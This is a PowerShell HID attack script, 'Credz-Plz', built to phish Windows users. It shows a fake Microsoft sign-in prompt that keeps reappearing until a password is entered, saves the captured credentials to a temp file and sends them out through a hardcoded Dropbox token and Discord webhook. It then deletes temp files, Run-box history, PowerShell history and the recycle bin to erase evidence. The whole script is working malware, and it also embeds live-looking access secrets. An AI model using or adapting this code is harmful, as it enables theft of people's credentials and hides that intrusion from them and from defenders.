############################################################################################################################################################                      
#                                  |  ___                           _           _              _             #              ,d88b.d88b                     #                                 
# Title        : Credz-Plz         | |_ _|   __ _   _ __ ___       | |   __ _  | | __   ___   | |__    _   _ #              88888888888                    #           
# Author       : I am Jakoby       |  | |   / _` | | '_ ` _ \   _  | |  / _` | | |/ /  / _ \  | '_ \  | | | |#              `Y8888888Y'                    #           
# Version      : 1.0               |  | |  | (_| | | | | | | | | |_| | | (_| | |   <  | (_) | | |_) | | |_| |#               `Y888Y'                       #
# Category     : Credentials       | |___|  \__,_| |_| |_| |_|  \___/   \__,_| |_|\_\  \___/  |_.__/   \__, |#                 `Y'                         #
# Target       : Windows 7,10,11   |                                                                   |___/ #           /\/|_      __/\\                  #     
# Mode         : HID               |                                                           |\__/,|   (`\ #          /    -\    /-   ~\                 #             
#                                  |  My crime is that of curiosity                            |_ _  |.--.) )#          \    = Y =T_ =   /                 #      
#                                  |   and yea curiosity killed the cat                        ( T   )     / #   Luther  )==*(`     `) ~ \   Hobo          #                                                                                              
#                                  |    but satisfaction brought him back                     (((^_(((/(((_/ #          /     \     /     \                #    
#__________________________________|_________________________________________________________________________#          |     |     ) ~   (                #
#  tiktok.com/@i_am_jakoby                                                                                   #         /       \   /     ~ \               #
#  github.com/I-Am-Jakoby                                                                                    #         \       /   \~     ~/               #         
#  twitter.com/I_Am_Jakoby                                                                                   #   /\_/\_/\__  _/_/\_/\__~__/_/\_/\_/\_/\_/\_#                     
#  instagram.com/i_am_jakoby                                                                                 #  |  |  |  | ) ) |  |  | ((  |  |  |  |  |  |#              
#  youtube.com/c/IamJakoby                                                                                   #  |  |  |  |( (  |  |  |  \\ |  |  |  |  |  |#
############################################################################################################################################################

<#
.SYNOPSIS
	This script is meant to trick your target into sharing their credentials through a fake authentication pop up message

.DESCRIPTION 
	A pop up box will let the target know "Unusual sign-in. Please authenticate your Microsoft Account"
	This will be followed by a fake authentication ui prompt. 
	If the target tried to "X" out, hit "CANCEL" or while the password box is empty hit "OK" the prompt will continuously re pop up 
	Once the target enters their credentials their information will be uploaded to either your Dropbox or Discord webhook for collection

.Link
	https://developers.dropbox.com/oauth-guide		# Guide for setting up your DropBox for uploads

#>

#------------------------------------------------------------------------------------------------------------------------------------
# This is for if you want to host your own version of the script

# $db = "YOUR-DROPBOX-ACCESS-TOKEN"

# $dc = "https://discord.com/api/webhooks/1485053066335223888/58b3fBc2aJ4bTVjGeT0JUqpxOhoY08f-QwABxtltTtDMolOU6jZuSF2zXYKCJTcNBiy-"

#------------------------------------------------------------------------------------------------------------------------------------

$FileName = "$env:USERNAME-$(get-date -f yyyy-MM-dd_hh-mm)_User-Creds.txt"

#------------------------------------------------------------------------------------------------------------------------------------

<#

.NOTES 
	This is to generate the ui.prompt you will use to harvest their credentials
#>

function Get-Creds {

    $form = $null

    while ($form -eq $null)
    {
        $cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); 
        $cred.getnetworkcredential().password

        if([string]::IsNullOrWhiteSpace([Net.NetworkCredential]::new('', $cred.Password).Password))
        {
            if(-not ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.ManifestModule -like "*PresentationCore*" -or $_.ManifestModule -like "*PresentationFramework*" }))
            {
                Add-Type -AssemblyName PresentationCore,PresentationFramework
            }

            $msgBody = "Credentials cannot be empty!"
            $msgTitle = "Error"
            $msgButton = 'Ok'
            $msgImage = 'Stop'
            $Result = [System.Windows.MessageBox]::Show($msgBody,$msgTitle,$msgButton,$msgImage)
            Write-Host "The user clicked: $Result"
            $form = $null
        }
        
        else{
            $creds = $cred.GetNetworkCredential() | fl
            return $creds
        }
    }
}

#----------------------------------------------------------------------------------------------------

<#

.NOTES 
	This is to pause the script until a mouse movement is detected
#>

function Pause-Script{
Add-Type -AssemblyName System.Windows.Forms
$originalPOS = [System.Windows.Forms.Cursor]::Position.X
$o=New-Object -ComObject WScript.Shell

    while (1) {
        $pauseTime = 3
        if ([Windows.Forms.Cursor]::Position.X -ne $originalPOS){
            break
        }
        else {
            $o.SendKeys("{CAPSLOCK}");Start-Sleep -Seconds $pauseTime
        }
    }
}

#----------------------------------------------------------------------------------------------------

# This script repeadedly presses the capslock button, this snippet will make sure capslock is turned back off 

function Caps-Off {
Add-Type -AssemblyName System.Windows.Forms
$caps = [System.Windows.Forms.Control]::IsKeyLocked('CapsLock')

#If true, toggle CapsLock key, to ensure that the script doesn't fail
if ($caps -eq $true){

$key = New-Object -ComObject WScript.Shell
$key.SendKeys('{CapsLock}')
}
}
#----------------------------------------------------------------------------------------------------

<#

.NOTES 
	This is to call the function to pause the script until a mouse movement is detected then activate the pop-up
#>

Pause-Script

Caps-Off

Add-Type -AssemblyName PresentationCore,PresentationFramework
$msgBody = "Please authenticate your Microsoft Account."
$msgTitle = "Authentication Required"
$msgButton = 'Ok'
$msgImage = 'Warning'
$Result = [System.Windows.MessageBox]::Show($msgBody,$msgTitle,$msgButton,$msgImage)
Write-Host "The user clicked: $Result"

$creds = Get-Creds

#------------------------------------------------------------------------------------------------------------------------------------

<#

.NOTES 
	This is to save the gathered credentials to a file in the temp directory
#>

echo $creds >> $env:TMP\$FileName

#------------------------------------------------------------------------------------------------------------------------------------

<#

.NOTES 
	This is to upload your files to dropbox
#>

$db = "sl.u.AGb74tA9cS_u8LjLekOeFy89cYYuHgj7T9udigd3hxvaPtMBs441TVonIz2Hy01224OrcCAQ1dx98hi9mqEokK165aI8qQKoMqaOzjrErOckDWRmE0bBgJB98C2Rzf_qD49ZLfwW6p8CdsA8ttslC2dVQrKrlGSsECbocQt3qiKzuRP_dIIy5i4Cjop-qZACq6sZ4uaju-ZW8MKL_ozchR4hs76U-q_PeQfKWfa_0OsYlczbKgb_lUy4UzxN_0bGP1owjbDcdAomcP32EKUsYiLelDeTRl4DtUW1LI8Q0Phkl3niAM9MKUODPy2YX1nRDUI389WtyePLmrxdAOJuAx3LFLDZlNEm9dNedJqL9VAYeBPg9GLO6I8tASOOElRGU6Q2W-_j_EyGeRf6QJdF3fCT2-_NyO27K5uX2CS77EmNZ4vB4qJWBlhjnBROKWOSQX2QaENIP__N3w2V0FGeCpZYYUkYp3x6Zml9nsLCMO69kpFvkipqMJqtV6EJWZdp5-4t0raC_k0Np9qSWJ1KBeHyzvo9RMZCxvG5uKrPhTe2FUADRJ_BIllpD7_fIVN-HyVQPHUDUf07e8HVYZUQfmap15chVJsquxBKZ__x0dqF-mZCpm96Z5ffO-akXuY62qDFeNlXTVjE1QH1pxN5M4vuag-GvTPE5kzToqK4kaIvuiGeKsK8882qE1IVABDAVixrghoDwV-LfXZV4EYP_yqFoYeW6oJdKloOzpJPYmlfPQgp6IfLi3hLmZymdvGZvw1LncPM73xbeVdGN0o7cke_Hd2EGs_wiSdCzYuu6QL6_6hADX6271eNZHafGxMSSN_BnILuAH9jInhur4h0hNya48JomIlYyiczQNtRT4xjMrCo8dp2_fszj8Yss-igIg-Qdu5Jabug1ozMr30iUAiCWLIX4pd5unOPLlj5d4JODD1fnN_JzkFv2IRU8SHKxd-2zOzTGJSgCMXsCRsj8PbYlQHZHJOa-o5FthDRy4rEJQa0NaU24cE6iWbNjTCbcYNx0WY2mI2aiHpT9fU7wDY9ITOWg6xhslYw_tUo8d1NbtXaasIaC-S95wrVhamj3dfFoQzN2oDy8hYcniZdSzJRm02Ec_Lr0UPNYH6ruqqV2ZtbHDI5O7-eaKPRKJ9YP3KcjtZ8hbB5VWBIGykS9BenrRrZUrMv02RmUbArLHCZXDaZ47_LV0h3dWhykYXGrpJAiuItBCjkgZNObrmaQu2VT9Sxuq1-pjPgdws7NwnAPyeMZJUC9IEOPUeCjBohgIVBpgzc2a4QwY9ny2aceLUB"
$FileName = "test.txt"
function DropBox-Upload {

[CmdletBinding()]
param (
	
[Parameter (Mandatory = $True, ValueFromPipeline = $True)]
[Alias("f")]
[string]$SourceFilePath
) 
$outputFile = Split-Path $SourceFilePath -leaf
$TargetFilePath="/$outputFile"
$arg = '{ "path": "' + $TargetFilePath + '", "mode": "add", "autorename": true, "mute": false }'
$authorization = "Bearer " + $db
$headers = New-Object "System.Collections.Generic.Dictionary[[String],[String]]"
$headers.Add("Authorization", $authorization)
$headers.Add("Dropbox-API-Arg", $arg)
$headers.Add("Content-Type", 'application/octet-stream')
Invoke-RestMethod -Uri https://content.dropboxapi.com/2/files/upload -Method Post -InFile $SourceFilePath -Headers $headers
}

if (-not ([string]::IsNullOrEmpty($db))) {
    DropBox-Upload -f "$env:TEMP\$FileName"
}
#------------------------------------------------------------------------------------------------------------------------------------

function Upload-Discord {

[CmdletBinding()]
param (
    [parameter(Position=0,Mandatory=$False)]
    [string]$file,
    [parameter(Position=1,Mandatory=$False)]
    [string]$text 
)

$hookurl = "https://discord.com/api/webhooks/1485053066335223888/58b3fBc2aJ4bTVjGeT0JUqpxOhoY08f-QwABxtltTtDMolOU6jZuSF2zXYKCJTcNBiy-"

$Body = @{
  'username' = $env:username
  'content' = $text
}

if (-not ([string]::IsNullOrEmpty($text))){
Invoke-RestMethod -ContentType 'Application/Json' -Uri $hookurl  -Method Post -Body ($Body | ConvertTo-Json)};

if (-not ([string]::IsNullOrEmpty($file))){curl.exe -F "file1=@$file" $hookurl}
}

if (-not ([string]::IsNullOrEmpty($dc))){Upload-Discord -file $env:TMP\$FileName}

#------------------------------------------------------------------------------------------------------------------------------------

<#

.NOTES 
	This is to clean up behind you and remove any evidence to prove you were there
#>

# Delete contents of Temp folder 

rm $env:TEMP\* -r -Force -ErrorAction SilentlyContinue

# Delete run box history

reg delete HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU /va /f

# Delete powershell history

Remove-Item (Get-PSreadlineOption).HistorySavePath

# Deletes contents of recycle bin

Clear-RecycleBin -Force -ErrorAction SilentlyContinue

exit

